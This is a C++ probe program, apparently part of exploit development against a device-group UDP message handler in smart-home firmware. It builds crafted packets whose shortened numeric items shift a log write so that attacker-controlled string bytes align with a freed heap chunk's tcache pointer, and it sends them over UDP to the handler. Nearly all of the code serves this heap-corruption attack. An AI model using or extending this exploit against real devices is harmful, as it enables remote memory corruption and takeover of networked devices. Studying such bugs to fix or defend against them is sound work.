// Wire-only probe: same pinned sink and ProcessDeviceGroupMessage(), with an
// extra knob to shorten the decimal rendering of the last K numeric items
// (value 0x01 instead of 0x43). This shifts the item-log write offset by -1
// per shortened item, letting us align the string write with the freed
// neighbour chunk's tcache pointer. All bytes still come from the UDP packet.
#include "shim.h"
#include <vector>

void ProcessDeviceGroupMessage(uint8_t *, int);

static void put16(std::vector<uint8_t>& m, uint16_t v) {
  m.push_back(v & 0xff);
  m.push_back((v >> 8) & 0xff);
}

static std::vector<uint8_t> build_message(int numeric, int strings, int short_items, int string_len) {
  std::vector<uint8_t> message;
  const char header[] = DEVICE_GROUP_MESSAGE "g";
  for (size_t i = 0; i < sizeof(header); i++) message.push_back((uint8_t)header[i]);
  put16(message, 1);
  put16(message, 0);
  for (int i = 0; i < numeric; i++) {
    message.push_back(DGR_ITEM_LIGHT_BRI);
    message.push_back(i >= numeric - short_items ? 0x01 : 0x43);
  }
  for (int s = 0; s < strings; s++) {
    message.push_back(DGR_ITEM_COMMAND);
    message.push_back(string_len);
    for (int i = 0; i < string_len; i++) message.push_back(0x44);
    message.push_back(0);
  }
  message.push_back(DGR_ITEM_EOL);
  return message;
}

int main(int argc, char ** argv) {
  int numeric = argc > 1 ? atoi(argv[1]) : 1;
  int strings = argc > 2 ? atoi(argv[2]) : 0;
  int short_items = argc > 3 ? atoi(argv[3]) : 0;
  int string_len = argc > 4 ? atoi(argv[4]) : 8;
  if (numeric < 0 || numeric > 200 || strings < 0 || strings > 8 ||
      short_items < 0 || short_items > numeric || string_len < 1 || string_len > 64) return 2;

  device_groups = (struct device_group *)calloc(1, sizeof(struct device_group));
  if (!device_groups) return 3;
  strcpy(device_groups->group_name, "g");
  device_groups->message_header_length = 13;
  device_groups->outgoing_sequence = 1;
  device_groups->last_full_status_sequence = 0xffff;
  SettingsStorage.device_group_share_in = 0xffffffff;
  SettingsStorage.device_group_share_out = 0xffffffff;
  if (!device_groups_udp.beginMulticast(IPAddress{}, DEVICE_GROUPS_PORT)) return 5;

  auto message = build_message(numeric, strings, short_items, string_len);
  int sender = socket(AF_INET, SOCK_DGRAM, 0);
  if (sender < 0) return 6;
  struct sockaddr_in dst{};
  dst.sin_family = AF_INET;
  dst.sin_port = htons(DEVICE_GROUPS_PORT);
  inet_pton(AF_INET, "127.0.0.1", &dst.sin_addr);
  if (sendto(sender, message.data(), message.size(), 0,
             (struct sockaddr *)&dst, sizeof(dst)) != (ssize_t)message.size()) return 7;
  close(sender);
  printf("DGR_WIRE_SENT numeric=%d strings=%d short=%d slen=%d wire_len=%zu\n",
         numeric, strings, short_items, string_len, message.size());
  fflush(stdout);

  int length = device_groups_udp.parsePacket();
  if (length <= 0) { printf("DGR_WIRE_NO_PACKET\n"); return 8; }
  uint8_t packet_buffer[512];
  int received = device_groups_udp.read(packet_buffer, sizeof(packet_buffer) - 1);
  if (received > 0) {
    packet_buffer[received] = 0;
    if (!strncmp_P((char *)packet_buffer, DEVICE_GROUP_MESSAGE, sizeof(DEVICE_GROUP_MESSAGE) - 1)) {
      printf("DGR_WIRE_RECEIVED len=%d\n", received);
      fflush(stdout);
      ProcessDeviceGroupMessage(packet_buffer, received);
    }
  }
  printf("DGR_WIRE_DONE log_calls=%d log_len=%zu\n", g_log_calls, strlen(g_last_log));
  return 0;
}
